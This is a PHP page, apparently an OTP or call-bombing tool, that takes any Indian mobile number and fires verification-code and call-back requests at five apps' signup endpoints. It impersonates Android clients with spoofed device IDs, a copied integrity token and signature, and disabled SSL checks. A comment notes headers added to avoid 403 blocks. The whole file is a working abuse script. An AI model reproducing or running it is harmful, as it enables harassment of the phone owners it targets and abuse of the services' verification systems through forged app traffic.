<!DOCTYPE html>
<html>
<head>
    <title>API Executor</title>
</head>
<body>
    <h1>API Executor</h1>
    <form method="get" action="">
        <label for="mobile">Enter Mobile Number:</label>
        <input type="text" id="mobile" name="mobile" required>
        <button type="submit">Submit</button>
    </form>

    <?php
    if (isset($_GET['mobile'])) {
        $mobile = htmlspecialchars($_GET['mobile']);
        
        // Array of all APIs
        $apis = [
            // API 1: GetZype
            [
                "name" => "GetZype Signinup Code",
                "url" => "https://stage-api-gateway.getzype.com/auth/signinup/code",
                "method" => "POST",
                "headers" => [
                    "Content-Type: application/json; charset=utf-8",
                    "User-Agent: okhttp/3.9.1",
                    "Accept: application/json"
                ],
                "data" => json_encode(["hashKey" => "", "phoneNumber" => "+91" . $mobile])
            ],
            
            // API 2: YollaCalls Register
            [
                "name" => "YollaCalls Register",
                "url" => "https://api.yollacalls.com/register",
                "method" => "POST",
                "headers" => [
                    "User-Agent: com.yollacalls/4.81 (Redmi 6; Android 9; en_IN)",
                    "Connection: Keep-Alive",
                    "Accept: application/json",
                    "Accept-Encoding: gzip",
                    "Accept-Charset: UTF-8",
                    "Accept-Language: en",
                    "Device-id: c05429ea18362cc772eb850ffacd7dd4dfd428b5",
                    "Content-Type: application/x-www-form-urlencoded; charset=UTF-8"
                ],
                "data" => http_build_query([
                    "country" => "IN",
                    "device[hardware]" => "mt6765",
                    "device[app_version_code]" => "5334",
                    "device[model]" => "Redmi 6",
                    "sign" => "DF858242FBC5E8AC70794FC1DB088765",
                    "device[timezone]" => "GMT+5",
                    "language" => "en",
                    "device[language]" => "en",
                    "device[ad_id]" => "f7b27fba-3bcc-48ad-9964-6e853374c735",
                    "device[rooted]" => "true",
                    "integrity_token" => "CowDARCnMGv5NTCWxrBxOT6N9tJhzRxoQ7uFuGWMkzNLdzN9lJeAtZVqZ311gtxL5lIk1OxXG6J5iOXqCyDabGWvO_60JhIrOy3B8xhcvJCFqGU_ie2r5Rrh1eRumUG-G_91hxQbzsbmLfubInxNOtdDbZQEa70xHXu1Eq_nImL2BAs5XBGLoFcdaSOx1iK8w8a0eewaSiDXTh-BaP1rUM72febIcbv8Eh2gXcr1la843nlslXonesNHa7San0CadK52uCiY4xsSFM0pMtizuonNNeZX6KaAT2doar7XU1kkLsmUOJ-SZpSqqqjTnucBBPGUZGUmemnXkJH32B4uaHPcRiPsP8f0MwoC-3qFIEhVzNATrEQUaSt0ajzQWohRMCf4V1jfK-sSRJk_Bxag2HApdonY5xBuPAvezazGX0KFbnSYolerEc7zGhS9UbRsxX6wGPjvfwwG-c9RKWEJppVpsKiXMggApHGnOZX7LqEmGwB6zD6YwgMJpqxPd9M7nh5b6KWc9Y0xIBNusPOqGl8BgDOl7B6Aek350jcYFenmbi9II9pNEvecv99YKJJZH8_dd1_sycrCSwfj8sEyVN85rjkJwwU_Uyqcbq2n7qiGApzfHsThvU5owBjhuN8w-5ajps9mp2wJLrKAMZ-0AiJDAYAzpew7BhYplL7KquBr0NFF9VSzRY0YD02J4u8T8pyi_VxfYKBWMmg50WTbl7j0peKzfBpwQkbJ-Z_zGQn3-O8orQ",
                    "device[product]" => "cereus",
                    "device[android_id]" => "53c068c59d3f0a62",
                    "phone" => "91" . $mobile,
                    "verify_by" => "callback",
                    "device[platform]" => "android",
                    "device[device_id]" => "c05429ea18362cc772eb850ffacd7dd4dfd428b5",
                    "device[push_token]" => "foSM6EpKQ5yGDwaxBJ1Q6l:APA91bHqG8L6ahpF8JNfkvCCk4-2hRozH2rfZ6jhlAIa9nq3YguSvwVWnTBf88bqhzg209NzKXTQ3nGnMSi3cy37Io5f8RnC5EgxXTPDCgllp45XLe3oHHg",
                    "device[system_version]" => "9",
                    "device[emulator]" => "false"
                ])
            ],
            
            // API 3: HeyoPhone Send OTP
            [
                "name" => "HeyoPhone Send OTP",
                "url" => "https://api.heyophone.com/heyo/v1/otp/send",
                "method" => "POST",
                "headers" => [
                    "User-Agent: okhttp/4.12.0",
                    "Accept: application/json, text/plain, */*",
                    "Accept-Encoding: gzip",
                    "Content-Type: application/json",
                    "x-requested-with: XMLHttpRequest",
                    "authorization: ",
                    "x-device-id: f461d071a6b39dff",
                    "x-device-type: android"
                ],
                "data" => json_encode([
                    "country_code" => "+91",
                    "number" => $mobile,
                    "via" => "call"
                ])
            ],
            
            // API 4: Telz Validate Phone Number
            [
                "name" => "Telz Validate Phone Number",
                "url" => "https://api.telz.com/app/validate_phonenumber",
                "method" => "POST",
                "headers" => [
                    "User-Agent: Telz-Android/17.5.48",
                    "Accept-Encoding: gzip",
                    "Content-Type: application/json; charset=UTF-8"
                ],
                "data" => json_encode([
                    "android_id" => "f1c4eec96b06606b",
                    "app_version" => "17.5.48",
                    "event" => "validate_phonenumber",
                    "os" => "android",
                    "os_version" => "9",
                    "phone" => "+91" . $mobile,
                    "region" => "IN",
                    "ts" => round(microtime(true) * 1000),
                    "uuid" => "5605a2e0-0091-4a91-b711-a998126582ae"
                ])
            ],
            
            // API 5: Telz Auth Call (runs 10 seconds after validation)
            [
                "name" => "Telz Auth Call",
                "url" => "https://api.telz.com/app/auth_call",
                "method" => "POST",
                "headers" => [
                    "User-Agent: Telz-Android/17.5.48",
                    "Accept-Encoding: gzip",
                    "Content-Type: application/json; charset=UTF-8"
                ],
                "data" => json_encode([
                    "android_id" => "f1c4eec96b06606b",
                    "app_version" => "17.5.48",
                    "attempt" => "0",
                    "event" => "auth_call",
                    "lang" => "en",
                    "os" => "android",
                    "os_version" => "9",
                    "phone" => "+91" . $mobile,
                    "ts" => round(microtime(true) * 1000),
                    "uuid" => "5605a2e0-0091-4a91-b711-a998126582ae"
                ])
            ]
        ];
        
        // Execute all APIs
        foreach ($apis as $index => $api) {
            // For Telz Auth Call, add delay after validation
            if ($api['name'] == "Telz Auth Call") {
                echo "<p><strong>Waiting 10 seconds before auth call...</strong></p>";
                echo "<p>⏱️ Please wait...</p>";
                flush();
                sleep(10);
            }
            
            echo "<h3>" . ($index + 1) . ". " . $api['name'] . "</h3>";
            
            $ch = curl_init();
            curl_setopt($ch, CURLOPT_URL, $api['url']);
            curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $api['method']);
            curl_setopt($ch, CURLOPT_HTTPHEADER, $api['headers']);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $api['data']);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
            curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
            curl_setopt($ch, CURLOPT_TIMEOUT, 30);
            
            // Additional headers to avoid 403
            curl_setopt($ch, CURLOPT_HTTPHEADER, array_merge($api['headers'], [
                'Cache-Control: no-cache',
                'Pragma: no-cache'
            ]));
            
            $response = curl_exec($ch);
            $httpcode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
            $error = curl_error($ch);
            curl_close($ch);
            
            echo "<p><strong>API URL:</strong> " . $api['url'] . "</p>";
            echo "<p><strong>Status Code:</strong> " . $httpcode . "</p>";
            
            if ($error) {
                echo "<p><strong>Error:</strong> " . $error . "</p>";
            }
            
            if ($response) {
                echo "<p><strong>Response:</strong> " . htmlspecialchars($response) . "</p>";
                
                // Decode and beautify JSON response if valid
                $decoded = json_decode($response, true);
                if ($decoded) {
                    echo "<p><strong>Formatted Response:</strong></p>";
                    echo "<pre>" . htmlspecialchars(json_encode($decoded, JSON_PRETTY_PRINT)) . "</pre>";
                }
            } else {
                echo "<p><strong>Response:</strong> Empty response</p>";
            }
            
            echo "<hr>";
        }
    }
    ?>
</body>
</html>

